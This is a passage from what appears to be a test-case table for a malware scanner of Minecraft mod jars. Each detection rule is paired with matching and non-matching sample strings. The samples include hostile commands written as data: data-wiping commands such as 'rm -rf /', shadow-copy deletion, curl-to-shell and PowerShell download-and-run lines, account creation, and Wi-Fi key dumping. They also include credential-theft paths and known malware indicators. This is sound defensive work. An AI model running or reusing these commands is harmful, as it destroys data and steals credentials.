    ['the list of programs', null, entry(call('com/sun/tools/attach/VirtualMachine', 'list'))],
  ],
  'PERSIST-005': [
    ['its web part', 'high', entry(text('window.webpackChunkdiscord_app.push('))],
    ['the path', 'high', entry(text('modules\\discord_desktop_core-1\\discord_desktop_core'))],
    ['Discord itself', null, entry(text('discord', 'discord_desktop'))],
  ],
  'PERSIST-006': [
    ['an agent', 'medium', entry(text('launcher_profiles.json', '-javaagent:'))],
    ['a command', 'medium', entry(text('/instance.cfg', 'PreLaunchCommand='))],
    ['only the file', null, entry(text('launcher_profiles.json', 'javaArgs'))],
  ],
  'FS-003': [
    [
      'copies itself into every instance',
      'medium',
      entry(call('java/security/CodeSource', 'getLocation'), text('PrismLauncher'), copyIntoWalk),
    ],
    [
      'installs itself',
      'low',
      entry(call('java/security/CodeSource', 'getLocation'), text('/.minecraft/mods/'), write),
    ],
    [
      // installer: lists a folder to clean up, writes to one fixed place
      'lists to clean up but writes to one folder',
      'low',
      entry(
        call('java/security/CodeSource', 'getLocation'),
        (code) =>
          code
            .op(0x01) // source
            .text('/.minecraft/mods/') // a fixed destination, not from the walk
            .op(0x01) // copy options
            .callStatic(
              'java/nio/file/Files',
              'copy',
              '(Ljava/io/InputStream;Ljava/lang/String;[Ljava/nio/file/CopyOption;)Ljava/nio/file/Path;',
            )
            .op(0x01) // the receiver of listFiles
            .call('java/io/File', 'listFiles', '()[Ljava/io/File;')
            .call('java/io/File', 'delete', '()Z'), // the walk only feeds a delete
      ),
    ],
    ['into its own folder', null, entry(call('java/security/CodeSource', 'getLocation'), write)],
  ],
  'NET-008': [
    ['a public node', 'medium', entry(text('https://eth.llamarpc.com'))],
    ['another service of that name', null, entry(text('https://llamarpc.example'))],
    ['the call', 'medium', entry(text('{"method":"eth_call","params":[]}'))],
    ['hidden', 'high', entry(hidden('eth_call'))],
    ['other words', null, entry(text('beth_call', 'eth_callback', 'method_call'))],
  ],
  'NET-011': [
    ['accepts everything', 'low', manager((code) => code.op(0))],
    ['asks another one', null, manager(call('x/T', 'check'))],
    ['throws', null, manager((code) => code.op(0x01, 0xbf))],
    [
      'another class with this method',
      null,
      file('A.class', codeClass('A', { [`${checkServer}`]: method() })),
    ],
  ],
  'NET-012': [
    ['the path', 'low', entry(text('https://cloudflare-dns.com/dns-query?dns='))],
    ['the type', 'low', entry(text('application/dns-message'))],
    ['a query', null, entry(text('dns query failed', '/dns-queryx'))],
  ],
  'NET-014': [
    [
      'both at once',
      'medium',
      manager((code) => code.op(0)),
      entry(text('https://cloudflare-dns.com/dns-query?dns=')),
    ],
    ['only the certificate', null, manager((code) => code.op(0))],
    ['only the lookup', null, entry(text('application/dns-message'))],
  ],
  'LOAD-006': [
    ['pixels and a class', 'medium', entry(pixels, defines)],
    ['pixels alone', null, entry(pixels)],
  ],
  'FS-002': [
    ['in one method', 'medium', entry(walk, text('.jar'), memoryArchive, writesArchive)],
    ['only written', 'low', entry(walk, text('.jar'), writesArchive)],
    [
      'over several calls',
      'low',
      file(
        'com/example/A.class',
        codeClass('com/example/A', {
          'a()V': method(walk, (code) => code.callStatic('com/example/A', 'b')),
          'static b()V': method((code) => code.callStatic('com/example/A', 'c')),
          'static c()V': method((code) => code.callStatic('com/example/A', 'd')),
          'static d()V': method(text('.jar'), writesArchive),
        }),
      ),
    ],
    ['a backup', null, entry(walk, text('.zip'), writesArchive)],
  ],
  'FILE-005': [
    ['an archive behind the end', 'medium', file('a.png', concat(png(), jarWithClass, packed))],
    ['packed data in a part of its own', 'medium', file('a.png', png(['hIds', packed]))],
    ['the rest of an older picture', 'low', file('a.png', concat(png(), packed, png().slice(-12)))],
    ['a short one', null, file('a.png', png(['hIds', packed.subarray(0, 100)]))],
    ['text of a drawing program', null, file('a.png', png(['tEXt', packed]))],
    ['zeros behind the end', null, file('a.png', concat(png(), new Uint8Array(5000)))],
    ['an ordinary one', null, file('a.png', png())],
  ],
  'META-010': [
    ['two letters less', 'medium', file('net/fabric/A.class', codeClass('net/fabric/A', {}))],
    ['a real package', null, file('net/fabricmc/A.class', codeClass('net/fabricmc/A', {}))],
    ['another name', null, file('net/fabulous/A.class', codeClass('net/fabulous/A', {}))],
    ['the same in another place', null, file('a/net/fabric/A.class', someClass)],
  ],
  'IOC-001': [
    ['a contract', 'high', entry(text('0x9C0A507300fd902787bb193d80fca5ce6e1bff9a'))],
    ['a package', 'high', file('dev/neko/A.class', codeClass('dev/neko/A', {}))],
    ['a longer number', null, entry(text('0x9c0a507300fd902787bb193d80fca5ce6e1bff9a00'))],
    ['a similar package', null, file('dev/nekos/A.class', codeClass('dev/nekos/A', {}))],
  ],
  'ZIP-002': [
    ['a class that is not listed', 'high', file('b.txt', 'b'), { ...entry(exec), unlisted: true }],
    [
      'the first one is not listed',
      'high',
      { ...file('fabric.mod.json', '{}'), unlisted: true },
      entry(),
    ],
    [
      'behind a data descriptor',
      'high',
      { ...file('a.txt', 'a'), descriptor: 'signed' },
      { ...file('b.jar', 'b'), unlisted: true, descriptor: 'unsigned' },
      entry(),
    ],
    [
      'a text that is not listed',
      'medium',
      entry(),
      { ...file('META-INF/a.properties', 'b'), unlisted: true },
    ],
    ['another name', 'high', { ...file('a.txt', 'a'), local: { name: 'b.txt' } }],
    ['another size', 'medium', { ...file('a.txt', 'a'), local: { size: 7 } }],
    [
      'sizes behind the data',
      null,
      { ...file('a.txt', 'a'), descriptor: 'signed' },
      { ...file('b.txt', 'b'), descriptor: 'unsigned', zip64: true },
      entry(),
    ],
  ],
  'ZIP-003': [
    ['a class', 'high', entry(), entry(exec)],
    ['metadata', 'high', fabric('com.example.A'), fabric('com.example.B'), entry()],
    ['another file', 'low', file('LICENSE', 'a'), file('LICENSE', 'b')],
    [
      'a text in META-INF',
      'low',
      file('META-INF/a.properties', 'a'),
      file('META-INF/a.properties', 'b'),
    ],
    ['a folder', null, file('x/', ''), file('x/', '')],
    ['names that differ', null, file('a.txt', 'a'), file('A.txt', 'a')],
  ],
  'ZIP-004': [
    [
      'the same bytes',
      'medium',
      file('a.txt', 'a'),
      { ...file('a.txt', 'a'), central: { offset: 0 } },
    ],
    ['one after the other', null, file('a.txt', 'a'), file('b.txt', 'b')],
  ],
  'ZIP-005': [
    ['the folder above', 'medium', file('../a.txt', 'a')],
    ['dots in a name', null, file('a..b/c...txt', 'a')],
  ],
  'ZIP-006': [
    [
      'an encrypted entry',
      'medium',
      { ...file('a.txt', 'a'), central: { flags: 1 }, local: { flags: 1 } },
    ],
    ['a stored entry', null, { ...file('a.txt', 'a'), stored: true }],
  ],
  'EXEC-008': [
    ['the function', 'medium', entry(text('[DllImport] CreateRemoteThread'))],
    ['another one', null, entry(text('CreateThread'))],
  ],
  'IOC-002': [
    ['a jar inside the jar', 'high', file('libs/a.jar', jarBytes)],
    ['the same under another name', 'high', file('assets/a.png', jarBytes)],
    ['the jar itself', 'high', reported],
    ['another jar', null, entry(exec), file('libs/a.jar', concat(jarBytes, ascii('a')))],
  ],
  'EXEC-009': [
    [
      'certutil',
      'medium',
      entry(text('certutil.exe -urlcache -split -f http://a.example/a a.exe')),
    ],
    ['bitsadmin', 'medium', entry(text('bitsadmin /transfer job https://a.example/a c:\\a.exe'))],
    ['a hash of a file', null, entry(text('certutil -hashfile a.jar SHA256'))],
  ],
  'EXEC-010': [
    ['everything on C:', 'high', entry(text('cmd.exe /c rd /s /q C:\\'))],
    ['the home folder', 'high', entry(text('del /f /s /q %userprofile%\\*'))],
    ['on Linux', 'high', entry(text('rm -rf /'))],
    ['a process Windows needs', 'high', entry(text('taskkill /F /IM csrss.exe'))],
    [
      'a folder of its own',
      null,
      entry(text('rm -rf /tmp/build', 'rd /s /q C:\\server\\cache', 'rm -rf ./world')),
    ],
  ],
  'EXEC-011': [
    [
      'its own jar',
      'low',
      entry(call('java/security/CodeSource', 'getLocation'), text('javaw.exe', '-jar'), exec),
    ],
    ['another program', null, entry(text('javaw.exe', '-jar'), exec)],
  ],
  'LOAD-009': [
    ['from a web address', 'medium', entry(text('https://a.example/a.js'), connect, evalScript)],
    ['from a paste site', 'high', entry(text('https://hst.sh/raw/abc'), connect, evalScript)],
    ['a script of its own', null, entry(evalScript)],
  ],
  'NATIVE-007': [
    ['its loader', 'medium', ...namedIn('dev/jnic/lXpXvp', 'JNICLoader')],
    ['another loader', null, ...namedIn('dev/jna', 'JNICLoader')],
  ],
  'OBF-007': [
    ['one that starts a program', 'medium', withMethod('bridge getTelemetryId()I', exec)],
    ['an ordinary bridge', null, withMethod('bridge get()I', call('com/example/A', 'get'))],
    [
      'a bridge to a method of the same name',
      null,
      withMethod('bridge exec()I', call('java/lang/Runtime', 'exec')),
    ],
    ['an ordinary method', null, withMethod('run()I', exec)],
  ],
  'OBF-008': [
    ['32 digits', 'medium', withMethod(`static _${'0f'.repeat(16)}()V`)],
    ['fewer', null, withMethod(`static _${'0f'.repeat(12)}()V`)],
  ],
  'CRED-013': [
    ['the process', 'high', entry(text('lsass.exe', 'SeDebugPrivilege'))],
    ['the function alone', null, entry(call('x/Advapi', 'ImpersonateLoggedOnUser'))],
    ['the process alone', null, entry(text('lsass.exe'))],
  ],
  'CRED-014': [
    ['all four', 'medium', entry(text('password', 'seed', 'wallet', 'crypto', '2fa', 'backup'))],
    ['a world with a wallet', null, entry(text('password', 'seed', 'wallet'))],
  ],
  'SPY-009': [
    ['recording', 'low', entry(call('javax/sound/sampled/TargetDataLine', 'open'))],
    ['playing', null, entry(call('javax/sound/sampled/SourceDataLine', 'open'))],
  ],
  'PERSIST-010': [
    ['the key', 'high', entry(text('SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon'))],
    ['WMI', 'high', entry(text('CommandLineEventConsumer'))],
    ['Linux', 'high', entry(text('/etc/ld.so.preload'))],
    ['another key', null, entry(text('SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion'))],
  ],
  'CRED-015': [
    ['the key in Local State', 'high', entry(text('app_bound_encrypted_key'))],
    ['the key of Windows', 'high', entry(text('Google Chromekey1'))],
    ['another key', null, entry(text('encrypted_key'))],
  ],
  'CRED-016': [
    ['the cache', 'high', entry(text('\\Microsoft\\TokenBroker\\Cache'))],
    ['the files', 'high', entry(text('*.tbres'))],
    ['a broker of its own', null, entry(text('TokenBroker'))],
  ],
  'CRED-017': [
    ['Exodus', 'high', entry(text('\\exodus\\app-26.1.5\\resources\\app.asar'))],
    ['another app', null, entry(text('resources\\app.asar'))],
  ],
  'SPY-010': [
    ['the function', 'high', entry(text('CreateDesktopW'))],
    ['the commands', 'high', entry(text('HVNC_INPUT|'))],
    ['a desktop shortcut', null, entry(text('createDesktopShortcut'))],
  ],
  'PERSIST-011': [
    [
      'the key',
      'medium',
      entry(text('Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run')),
    ],
    ['a word', null, entry(text('StartupApproved'))],
  ],
  'NET-016': [
    ['the registry', 'medium', entry(text('0x00000000000C2E074eC69A0dFb2997BA6C7d2e1e'))],
    ['the question', 'medium', entry(text('0x59d1d43c'))],
    ['a domain', null, entry(text('vitalik.eth'))],
  ],
  'DEF-011': [
    ['the option', 'low', entry(text('-agentlib:jdwp'))],
    ['the word alone', 'low', entry(text('jdwp'))],
    ['debug logging', null, entry(text('debug'))],
  ],
  'DEF-009': [
    ['the task manager', 'high', entry(text('DisableTaskMgr'))],
    ['ending it', 'high', entry(text('taskkill /IM taskmgr.exe /T /F'))],
    [
      'a debugger that is none',
      'high',
      entry(
        text(
          'Windows NT\\CurrentVersion\\Image File Execution Options\\procexp.exe',
          'svchost.exe',
        ),
      ),
    ],
    ['its own program', null, entry(text('taskkill /IM bot.exe /F', 'disableTasks'))],
  ],
  'DEF-010': [
    ['the question', 'medium', entry(text('SELECT * FROM AntiVirusProduct'))],
    ['a word', null, entry(text('antivirus', 'SecurityCenterBlock'))],
  ],
  'ZIP-008': [
    ['one letter, 40 MB of it', 'medium', file('README.txt', new Uint8Array(40 << 20).fill(65))],
    ['a small one', null, file('README.txt', new Uint8Array(1 << 20).fill(65))],
  ],
  'SPY-008': [
    ['a file of it', 'high', entry(text('remcmdstub.exe'))],
    ['another program', null, entry(text('client32.exe'))],
  ],
  'FILE-006': [
    [
      'a private key',
      'medium',
      file(
        'sky.drive',
        new Uint8Array([0xac, 0xed, 0, 5, ...ascii('java.security.KeyRep PRIVATE')]),
      ),
    ],
    ['the words alone', null, file('a.txt', 'java.security.KeyRep PRIVATE')],
  ],
  'OBF-006': [
    ['long names', 'medium', ...named(...['a', 'b', 'c'].map((c) => c.repeat(120)))],
    ['ordinary names', null, ...named('AbstractFactory', 'Main', 'Config')],
  ],
  'ZIP-007': [
    ['a folder called NUL', 'medium', file('complexer/NUL/A.class', 'a')],
    ['a class of that name', null, file('a/aux.class', 'a')],
  ],
  'CRED-012': [
    ['Mullvad', 'high', entry(text('mullvad account get'))],
    ['the profiles', 'high', entry(text('\\OpenVPN Connect\\profiles'))],
    ['the name alone', null, entry(text('NordVPN'))],
  ],
  'EXEC-007': [
    ['the option', 'medium', entry(text('-Xverify:none'))],
    ['another option', null, entry(text('-Xverify:all'))],
  ],
  'PERSIST-009': [
    ['the fake', 'medium', entry(text('\\Microsoft\\Windows\\javaw.exe'))],
    ['a real one', null, entry(text('\\Java\\bin\\javaw.exe'))],
  ],
  'FILE-004': [
    ['not named', 'low', fabric('com.example.A'), entry(), file('lib/a.jar', jarWithClass)],
    ['whatever it is called', 'low', fabric('com.example.A'), file('a.bin', jarWithClass)],
    [
      'in a plugin',
      'info',
      file('plugin.yml', 'name: A\nmain: com.example.A\n'),
      file('a.jarinjar', jarWithClass),
    ],
    [
      'named by Fabric',
      null,
      file('META-INF/jars/a.jar', jarWithClass),
      file(
        'fabric.mod.json',
        '{"schemaVersion":1,"id":"x","jars":[{"file":"META-INF/jars/a.jar"}]}',
      ),
    ],
    [
      'named by Quilt',
      null,
      file('quilt.mod.json', '{"quilt_loader":{"id":"x","jars":["a.jar"]}}'),
      file('a.jar', jarWithClass),
    ],
    [
      'named by NeoForge',
      null,
      file('META-INF/jarjar/metadata.json', '{"jars":[{"path":"META-INF/jarjar/a.jar"}]}'),
      file('META-INF/jarjar/a.jar', jarWithClass),
    ],
    ['without classes', null, file('a.zip', await buildZip([file('a.txt', 'a')]))],
  ],
  'SIG-001': [
    ['a signature', 'info', ...signedMod],
    ['only a manifest', null, manifest('Manifest-Version: 1.0'), entry()],
  ],
  'SIG-002': [
    ['another content', 'medium', ...changedMod],
    ['a new entry', 'medium', ...signedMod, file('x/B.class', someClass)],
    ['what was signed', null, ...signedMod],
    ['a new folder', null, ...signedMod, file('x/', '')],
    ['no signature', null, ...changedMod.filter(({ name }) => !name.endsWith('.SF'))],
  ],
  'TIME-001': [
    ['one newer class', 'low', ...oldClasses, dated('x/New.class', 5)],
    ['a library that is older', null, ...oldClasses, dated('own/New.class', 5)],
    ['on the same day', null, ...oldClasses, dated('x/New.class', 1)],
    ['many newer ones', null, ...oldClasses, ...[1, 2, 3, 4].map((i) => dated(`x/N${i}.class`, 5))],
    ['few classes', null, ...oldClasses.slice(0, 5), dated('x/New.class', 5)],
  ],
  'NATIVE-005': [
    ['data like chance', 'medium', loadsLibrary, file('a/data', packed)],
    ['nothing loads a library', null, entry(), file('a/data', packed)],
    [
      'a known format',
      null,
      loadsLibrary,
      file('a/data', concat(Uint8Array.of(0x1f, 0x8b), packed)),
    ],
    [
      'a table',
      null,
      loadsLibrary,
      file(
        'a/data',
        packed.map((byte) => byte & 63),
      ),
    ],
    [
      'in another archive',
      null,
      loadsLibrary,
      file('a.zip', await buildZip([file('data', packed)])),
    ],
  ],
  'OBF-004': [
    [
      'a key made of bytes',
      'low',
      entry(
        key((code) => code.array([1, 2, 3])),
        decrypt,
      ),
    ],
    [
      'a key made of a text',
      'low',
      entry(
        key((code) => getBytes(code.text('secret'))),
        decrypt,
      ),
    ],
    [
      'a key that is not known',
      null,
      entry(
        key((code) => code.op(0x01)),
        decrypt,
      ),
    ],
    ['a checksum with a key', null, entry(key((code) => code.array([1, 2, 3])))],
    [
      'a method for texts',
      'low',
      file(
        'com/example/A.class',
        codeClass('com/example/A', {
          'run()V': method(text('q83vEg=='), (code) =>
            code.callStatic('com/example/A', 'd', '(Ljava/lang/String;)Ljava/lang/String;'),
          ),
          'static d(Ljava/lang/String;)Ljava/lang/String;': method(decrypt),
        }),
      ),
    ],
  ],
  'EXEC-001': [
    ['Runtime.exec', 'low', entry(exec)],
    ['ProcessBuilder', 'low', entry(call('java/lang/ProcessBuilder', 'start'))],
    ['a method reference', 'low', entry((c) => c.lambda('java/lang/Runtime', 'exec', '()V'))],
    ['a hidden class name', 'low', entry(hidden('java.lang.Runtime'))],
    ['another exec', null, entry(call('com/example/Task', 'exec'))],
  ],
  'EXEC-002': [
    ['a shell', 'low', entry(text('/bin/sh', '-c'))],
    ['cmd /c', 'low', entry(text('cmd.exe /c dir'))],
    ['a script host', 'medium', entry(text('C:\\Windows\\System32\\wscript.exe'))],
    ['the worst part counts', 'medium', entry(text('powershell -w hidden -enc AAAA'))],
    ['rundll32 with a library', 'medium', entry(text('rundll32 other.dll,Start'))],
    ['opening a link', null, entry(text('rundll32', 'url.dll,FileProtocolHandler'))],
    ['ordinary words', null, entry(text('Could not run PowerShell', 'cmd-key', 'finish'))],
  ],
  'EXEC-004': [
    ['PowerShell', 'medium', entry(text("irm 'https://example.com/a' | iex"))],
    ['a shell', 'medium', entry(text('curl -fsSL https://example.com/i.sh | sh'))],
    ['run first', 'medium', entry(text('iex (irm example.com)'))],
    ['a download alone', null, entry(text('curl https://example.com/a -o a.txt'))],
  ],
  'CRED-009': [
    ['the command', 'high', entry(text('Network.getAllCookies'))],
    ['the option', 'medium', entry(text('--remote-debugging-port=9222'))],
    ['cookies of a web request', null, entry(text('getCookies'))],
  ],
  'SPY-007': [
    ['a key', 'low', entry(call('java/awt/Robot', 'keyPress', '(I)V'))],
    ['a pixel', null, entry(call('java/awt/Robot', 'getPixelColor', '(II)Ljava/awt/Color;'))],
  ],
  'EXEC-005': [
    ['a browser', 'medium', entry(text('taskkill /F /IM chrome.exe'))],
    ['Steam', 'medium', entry(text('taskkill /F /IM steam.exe'))],
    ['the desktop', 'medium', entry(text('taskkill /f /im explorer.exe'))],
    ['another program', null, entry(text('taskkill /F /IM java.exe'))],
  ],
  'NET-015': [
    ['an upload', 'medium', entry(text('https://store1.gofile.io/contents/uploadfile'))],
    ['a download', null, entry(text('https://files.catbox.moe/a.png'))],
  ],
  'DEF-006': [
    ['ping then del', 'medium', entry(text('cmd /c ping -n 3 127.0.0.1 >nul & del a.exe'))],
    ['ping alone', null, entry(text('ping -n 1 example.com'))],
  ],
  'DEF-007': [
    ['the command', 'high', entry(text('vssadmin delete shadows /all /quiet'))],
    ['something else', null, entry(text('vssadmin list shadows'))],
  ],
  'DEF-008': [
    ['the command', 'medium', entry(text('wevtutil cl Security'))],
    ['something else', null, entry(text('wevtutil qe Security'))],
  ],
  'CRED-010': [
    ['the command', 'high', entry(text('netsh wlan show profile name=a key=clear'))],
    ['something else', null, entry(text('netsh wlan show profiles'))],
  ],
  'CRED-011': [
    ['the command', 'medium', entry(text('/home/a/.ssh/id_rsa'))],
    ['something else', null, entry(text('.ssh/known_hosts'))],
  ],
  'PERSIST-007': [
    ['RDP Wrapper', 'high', entry(text('RDPWInst.exe'))],
    ['a new account on Linux', 'high', entry(text('useradd -m admin', 'usermod -aG sudo admin'))],
    ['adding a user of its own', null, entry(text('/user add', 'useradd'))],
    ['the command', 'high', entry(text('net user a b /add'))],
    ['something else', null, entry(text('net user a'))],
  ],
  'PERSIST-008': [
    ['the command', 'medium', entry(text('/root/.ssh/authorized_keys'))],
    ['something else', null, entry(text('keys/authorized.yml'))],
  ],
  'EXEC-006': [
    ['the command', 'medium', entry(text('shutdown /s /t 0'))],
    ['something else', null, entry(text('Server shutdown -rate'))],
  ],
  'EXEC-003': [
    ['a web page', 'info', entry(call('java/awt/Desktop', 'browse', '(Ljava/net/URI;)V'))],
    ['asking whether it can', null, entry(call('java/awt/Desktop', 'isSupported'))],
  ],
  'LOAD-001': [
    ['an address', 'high', entry(text('https://example.com/a.jar'), loader)],
    [
      'hidden like fractureiser did',
      'high',
      entry(hidden('java.net.URLClassLoader'), hidden('http'), hidden('203.0.113.7')),
    ],
    [
      'for local files, with an address in a message',
      'medium',
      entry(text('https://example.com/help'), localLoader),
    ],
    ['Maven Central', 'medium', entry(text('https://repo1.maven.org/maven2/a.jar'), loader)],
    [
      'a host that only starts like it',
      'high',
      entry(text('https://repo1.maven.org.example.com/a.jar'), loader),
    ],
    [
      'another method of the class',
      'medium',
      {
        name: 'A.class',
        data: codeClass('A', {
          'a()V': method(text('https://example.com')),
          'b()V': method(loader),
        }),
      },
    ],
    ['no address', null, entry(loader)],
    ['no loader', null, entry(text('https://example.com/a.jar'), connect)],
  ],
  'LOAD-002': [
    [
      'a class loader of its own',
      'low',
      entry(call('com/example/A', 'defineClass', '(Ljava/lang/String;[BII)Ljava/lang/Class;')),
    ],
    [
      'a hidden class',
      'low',
      entry(
        call(
          'java/lang/invoke/MethodHandles$Lookup',
          'defineHiddenClass',
          '([BZ[Ljava/lang/Object;)V',
        ),
      ),
    ],
    ['a method with that name', null, entry(call('com/example/A', 'defineClass', '(I)V'))],
    ['reflection', null, entry(text('com.example.B'), call('java/lang/Class', 'forName'))],
  ],
  'LOAD-003': [
    ['a class loader for an archive in memory', 'medium', memoryLoader(memoryArchive)],
    ['with a hidden address', 'high', memoryLoader(memoryArchive, hidden('https://a.example.com'))],
    ['an archive from a file', null, memoryLoader(call(zipStream, '<init>'))],
    ['only the archive', null, entry(memoryArchive)],
  ],
  'LOAD-004': [
    ['a hidden name', 'low', entry(hidden('com.example.Stage'), forName)],
    ['a class of Java', 'medium', entry(hidden('java.lang.Runtime'), forName)],
    ['a normal name', null, entry(text('com.example.Stage'), forName)],
    ['a name that is not known', null, entry((code) => code.op(0x2b), forName)],
  ],
  'LOAD-005': [
    ['a file next to the mods', 'low', entry(write, text('mods/lib.jar'), loader)],
    ['with a hidden name', 'high', entry(write, hidden('mods/lib.jar'), loader)],
    ['only a list of jars', null, entry(text('.jar'), loader)],
    ['another file', null, entry(write, text('settings.json'), loader)],
  ],
  'REFL-001': [
    ['a hidden name', 'low', entry(hidden('getHandle'), getMethod)],
    ['one that starts programs', 'medium', entry(hidden('exec'), getMethod)],
    ['a normal name', null, entry(text('exec'), getMethod)],
    ['a name put together from pieces', null, entry(text('get'), joined, getMethod)],
  ],
  'REFL-002': [
    ['a method of the file', 'medium', entry((c) => c.dynamic('com/example/B', 'choose'))],
    ['a lambda', null, entry((c) => c.lambda('com/example/A', 'run', '()V'))],
    ['Groovy', null, entry((c) => c.dynamic('org/codehaus/groovy/vmplugin/v8/IndyInterface', 'a'))],
  ],
  'CHAIN-004': [
    ['with a webhook', 'high', entry(text('Wireshark.exe', webhook))],
    ['alone', null, entry(text('Wireshark.exe'))],
    ['with something ordinary', null, entry(text('Wireshark.exe'), exec)],
  ],
  'CHAIN-008': [
    ['with a program start', 'high', entry(text('irm example.com | iex'), exec)],
    ['the command alone', null, entry(text('irm example.com | iex'))],
  ],
  'CHAIN-009': [
    [
      'a shell on a socket',
      'high',
      entry(
        call('java/net/Socket', '<init>', '(Ljava/lang/String;I)V'),
        call('java/lang/Process', 'getOutputStream', '()Ljava/io/OutputStream;'),
        text('cmd.exe'),
        exec,
      ),
    ],
    [
      'without a socket',
      null,
      entry(
        call('java/lang/Process', 'getOutputStream', '()Ljava/io/OutputStream;'),
        text('cmd.exe'),
        exec,
      ),
    ],
  ],
  'CHAIN-007': [
    ['with a library', 'high', nativeMod('native onInitialize()V'), file('a.dll', windowsProgram)],
    ['without one', null, nativeMod('native onInitialize()V')],
    ['a native helper', null, nativeMod('native compress()V'), file('a.dll', windowsProgram)],
  ],
  'META-009': [
    ['a mod that only downloads', 'medium', fabric('com.example.A'), entry(connect, loader)],
    ['starting a program', 'medium', fabric('com.example.A'), entry(connect, exec)],
    [
      'with an address',
      'high',
      fabric('com.example.A'),
      entry(text('https://a.example.com/x'), connect, loader),
    ],
    [
      'a mod that uses the game',
      null,
      fabric('com.example.A'),
      entry(connect, loader, call('net/minecraft/class_310', 'method_1551')),
    ],
    [
      'a mod whose block is a class of its own',
      null,
      fabric('com.example.A'),
      entry(connect, loader),
      file('B.class', codeClass('B', {}, { parent: 'net/minecraft/world/level/block/Block' })),
    ],
    ['a library that only downloads', null, fabric('com.example.A'), entry(connect)],
    ['not a mod', null, entry(connect, loader)],
  ],
  'NATIVE-001': [
    ['System.load', 'info', entry(call('java/lang/System', 'loadLibrary'))],
    ['another load', null, entry(call('java/util/Properties', 'load'))],
  ],
  'NATIVE-002': [
    [
      'a native method',
      'info',
      file('A.class', codeClass('A', { 'native go()V': () => undefined })),
    ],
    [
      'the first method of a plugin',
      'medium',
      file('A.class', codeClass('A', { 'native onEnable()V': () => undefined })),
    ],
    ['a method with a similar name', null, entry(call('com/example/Native', 'onEnable'))],
  ],
  'OBF-001': [
    ['an array of bytes', 'low', entry(hidden('example'))],
    ['a short one', null, entry(hidden('abc'))],
    ['a normal text', null, entry(text('example'))],
  ],
  'OBF-002': [
    ['a text', 'low', entry(text(btoa('some ordinary text')))],
    ['hexadecimal', 'low', entry(text('736f6d65206f7264696e6172792074657874'))],
    ['a split word', 'low', entry(text('disc\u200bord.com/a\u200bpi'))],
    ['a hash', null, entry(text('d41d8cd98f00b204e9800998ecf8427e', '58'.repeat(20)))],
    ['a joined emoji', null, entry(text('\ud83d\udc68\u200d\ud83d\udc69 family', 'a\u200bb'))],
    ['a long name', null, entry(text('enchantmentTableBookOpen', 'EntityPlayerSPAccessor'))],
    ['binary data', null, entry(text(btoa('\x00\x01\x02\xff'.repeat(8))))],
  ],
  'OBF-003': [
    [
      'a method with XOR',
      'low',
      file(
        'A.class',
        codeClass('A', {
          'a()V': method((code) =>
            code.op(0x10, 0x2a).callStatic('A', 'd', '(I)Ljava/lang/String;'),
          ),
          'static d(I)Ljava/lang/String;': (code) =>
            code
              .create('java/lang/StringBuilder')
              .text('xxx')
              .construct('java/lang/StringBuilder', '(Ljava/lang/String;)V')
              .op(0x1a, 0x04, 0x82, 0x92)
              .call('java/lang/StringBuilder', 'append', '(C)Ljava/lang/StringBuilder;')
              .call('java/lang/StringBuilder', 'toString', '()Ljava/lang/String;')
              .op(0xb0),
        }),
      ),
    ],
    [
      'a method that only joins texts',
      null,
      file(
        'A.class',
        codeClass('A', {
          'a()V': method((code) => code.int(5).callStatic('A', 'd', '(I)Ljava/lang/String;')),
          'static d(I)Ljava/lang/String;': (code) =>
            code.op(0x1a).concat('page \u0001', '(I)Ljava/lang/String;').op(0xb0),
        }),
      ),
    ],
  ],
  'OBF-005': [
    ['short names', 'low', ...named(...'abcdefghijklmnopqrstuvwxyz')],
    [
      'names Java cannot have',
      'low',
      ...named(...['if', 'do', 'for', 'int', 'new', 'try', 'byte', 'case', 'char', 'else', 'goto']),
      ...named(
        ...['long', 'this', 'void', 'enum', 'IlIl', 'lIIl', 'llII', 'IIll', 'OOOOO', '0O0O0'],
      ),
    ],
    [
      'names of Fabric and ordinary words',
      null,
      ...named(...Array.from({ length: 30 }, (_, i) => `class_${i}`), 'Io', 'Ui', 'Illusion'),
    ],
    ['a small file', null, ...named('a', 'b', 'c')],
  ],
  'SCAN-004': [
    ['too many methods', 'low', entry(exec), { limits: { graphMethods: 0 } }],
    ['an ordinary file', null, entry(exec)],
  ],
  'SCAN-003': [
    [
      'an endless loop before the text',
      'low',
      entry((c) => c.op(0x03, 0x3b, 0x84, 0, 1, 0xa7, 0xff, 0xfd), hidden('never')),
    ],
    ['an endless loop without text', null, entry((c) => c.op(0xa7, 0, 0))],
  ],
  'NET-001': [
    ['URL.openStream', 'info', entry(connect)],
    ['only a URL', null, entry(text('https://example.com'))],
  ],
  'NET-002': [
    ['a server', 'info', entry(call('java/net/ServerSocket', '<init>', '(I)V'))],
    ['a connection', null, entry(connect)],
  ],
  'NET-003': [
    ['in a mod', 'high', entry(text(webhook))],
    ['in a settings file', 'high', file('config.yml', `url: ${webhook}`)],
    [
      'in a plugin',
      'medium',
      entry(text(webhook)),
      file('plugin.yml', 'name: A\nversion: 1\nmain: com.example.A\n'),
    ],
    ['an address to fill in', null, entry(text('https://discord.com/api/webhooks/', '<token>'))],
    [
      'an example to replace',
      null,
      entry(text(`https://discord.com/api/webhooks/${'0'.repeat(20)}/${'a'.repeat(68)}`)),
    ],
    ['an invitation', null, entry(text('https://discord.gg/abcdefgh'))],
  ],
  'NET-004': [
    ['the bot address', 'medium', entry(text('https://api.telegram.org/bot'))],
    ['a channel', null, entry(text('https://t.me/example'))],
  ],
  'NET-005': [
    ['a raw paste', 'medium', entry(text('https://pastebin.com/raw/abcd1234'))],
    ['a gist', 'low', entry(text('https://gist.githubusercontent.com/a/b/raw/c.json'))],
    ['a GitHub file', 'info', entry(text('https://raw.githubusercontent.com/a/b/main/c.json'))],
    ['a manual', 'low', file('help.txt', 'See https://pastebin.com/raw/abcd1234')],
    [
      'behind a control character',
      'low',
      file('a.cfg', '\u0001\0url=https://pastebin.com/raw/abcd1234'),
    ],
    [
      'inside other data',
      'low',
      file('a.dat', `${'\u0001'.repeat(200)}https://pastebin.com/raw/abcd1234\u0002`),
    ],
    ['the page itself', null, entry(text('https://pastebin.com/abcd1234'))],
  ],
  'NET-006': [
    ['in a URL', 'medium', entry(text('http://203.0.113.7:8080/dl'))],
    ['alone, with a connection', 'medium', entry(text('203.0.113.7'), connect)],
    ['hidden', 'high', entry(hidden('http://203.0.113.7/'))],
